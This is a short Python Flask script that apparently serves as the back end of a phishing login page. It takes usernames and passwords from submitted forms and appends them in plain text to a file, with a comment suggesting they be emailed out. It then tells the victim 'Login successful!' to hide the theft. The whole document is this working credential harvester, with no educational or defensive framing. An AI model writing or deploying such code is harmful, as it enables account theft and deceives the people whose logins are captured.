from flask import Flask, request

app = Flask(__name__)

@app.route('/your-server-url', methods=['POST'])
def login():
 username = request.form['username']
 password = request.form['password']
 # Save credentials to a file or send them to your email
 with open('credentials.txt', 'a') as f:
  f.write(f'Username: {username}, Password: {password}\n')
 return 'Login successful!'

if __name__ == '__main__':
 app.run(host='0.0.0.0', port=5000)
